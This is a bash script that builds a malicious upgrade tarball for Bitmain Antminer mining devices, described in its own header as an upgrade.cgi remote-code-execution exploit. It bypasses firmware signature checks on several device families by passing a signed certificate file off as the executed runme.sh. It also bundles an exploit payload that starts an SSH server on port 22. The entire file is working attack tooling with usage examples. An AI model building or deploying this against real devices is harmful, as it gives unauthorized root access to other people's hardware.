#!/bin/bash
# Build upgrade tarball for Bitmain Antminer (upgrade.cgi RCE exploit)
#
# Usage:
#   ./build.sh <patch> [root-group] [output.tar.gz]
#
# Patches:
#   pre2019            — no signature verification (old devices)
#   post_upgrade_2048  — 2048-bit RSA cert (Z15e, Z15j)
#   post_upgrade_4096  — 4096-bit RSA cert (most devices)
#
# Root groups (for post_upgrade_4096, selects cert.pem.sig):
#   zseries  (default) — Z9/Z11/Z15, B7, D5, DR3, DR5, L3+, L3++, S11, S15,
#                        S9-Hydro, S9 SE, S9k, T15, T9+
#   s17plus            — S17+
#   s17e               — S17e
#   t17                — T17
#   t17plus            — T17+
#   t17e               — T17e
#   k5                 — K5
#
# Examples:
#   ./build.sh post_upgrade_4096 zseries
#   ./build.sh post_upgrade_4096 s17plus
#   ./build.sh post_upgrade_2048
#   ./build.sh pre2019

set -eu

PATCH="${1:-post_upgrade_4096}"
ROOT_GROUP="${2:-zseries}"
OUTPUT="${3:-upgrade_${PATCH}_${ROOT_GROUP}.tar.gz}"
DIR="$(cd "$(dirname "$0")" && pwd)"
SRC="$DIR"
KEYS="$DIR/keys"

case "$OUTPUT" in
  /*) OUT_PATH="$OUTPUT" ;;
  *)  OUT_PATH="$DIR/$OUTPUT" ;;
esac

WORK="$(mktemp -d)"
trap 'rm -rf "$WORK"' EXIT

# 4096-bit cert.pem (identical across all devices)
CERT4096="$SRC/post_upgrade_4096/cert.pem"
# 2048-bit cert.pem
CERT2048="$SRC/post_upgrade_2048/cert.pem"

# Exploit script (starts dropbear on port 22)
EXPLOIT_4096_DIR="MIICIjANBgkqhkiG9w0BAQEFAAOCAg8AMIICCgKCAgEA4ooPHBWs3FHeIXLSs8N0"
EXPLOIT_2048_DIR="MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAvw1RVHdp+i+e5vQh0i"

case "$PATCH" in
  pre2019)
    # No signature verification — runme.sh is a regular script
    cp "$SRC/pre2019/runme.sh" "$WORK/"
    chmod 755 "$WORK/runme.sh"
    ;;
  post_upgrade_2048)
    # 2048-bit key — runme.sh symlink to cert.pem, runme.sh.sig = cert.pem.sig
    cp "$CERT2048" "$WORK/cert.pem"
    ln -s cert.pem "$WORK/runme.sh"
    cp "$SRC/post_upgrade_2048/runme.sh.sig" "$WORK/runme.sh.sig"
    cp "$SRC/post_upgrade_2048/flash.sh" "$WORK/flash.sh"
    cp -r "$SRC/post_upgrade_2048/$EXPLOIT_2048_DIR" "$WORK/"
    chmod 755 "$WORK/flash.sh" "$WORK/$EXPLOIT_2048_DIR/q"
    chmod 644 "$WORK/runme.sh.sig"
    ;;
  post_upgrade_4096)
    # 4096-bit key — runme.sh = cert.pem (real file), runme.sh.sig = cert.pem.sig
    # cert.pem.sig is root-group specific
    SIG="$KEYS/cert.pem.sig.$ROOT_GROUP"
    if [ ! -f "$SIG" ]; then
      echo "Unknown root group: $ROOT_GROUP" >&2
      echo "Available: $(ls "$KEYS" | sed 's/cert.pem.sig.//' | tr '\n' ' ')" >&2
      exit 1
    fi
    cp "$CERT4096" "$WORK/cert.pem"
    cp "$CERT4096" "$WORK/runme.sh"
    cp "$SIG" "$WORK/cert.pem.sig"
    cp "$SIG" "$WORK/runme.sh.sig"
    cp "$SRC/post_upgrade_4096/version_number" "$WORK/"
    cp -r "$SRC/post_upgrade_4096/$EXPLOIT_4096_DIR" "$WORK/"
    chmod 755 "$WORK/runme.sh" "$WORK/$EXPLOIT_4096_DIR/q"
    chmod 644 "$WORK/runme.sh.sig" "$WORK/cert.pem.sig"
    ;;
  *)
    echo "Unknown patch: $PATCH" >&2
    echo "Usage: $0 [pre2019|post_upgrade_2048|post_upgrade_4096] [root-group]" >&2
    exit 1
    ;;
esac

# Build tarball with clean metadata
MTIME=$(date +%s -d "1970-01-01 00:00:00 UTC")
cd "$WORK"
tar czf "$OUT_PATH" \
    --owner=0 --group=0 --numeric-owner \
    --mtime="@$MTIME" \
    $(ls -1)

echo "Built: $OUT_PATH ($(du -h "$OUT_PATH" | cut -f1))"
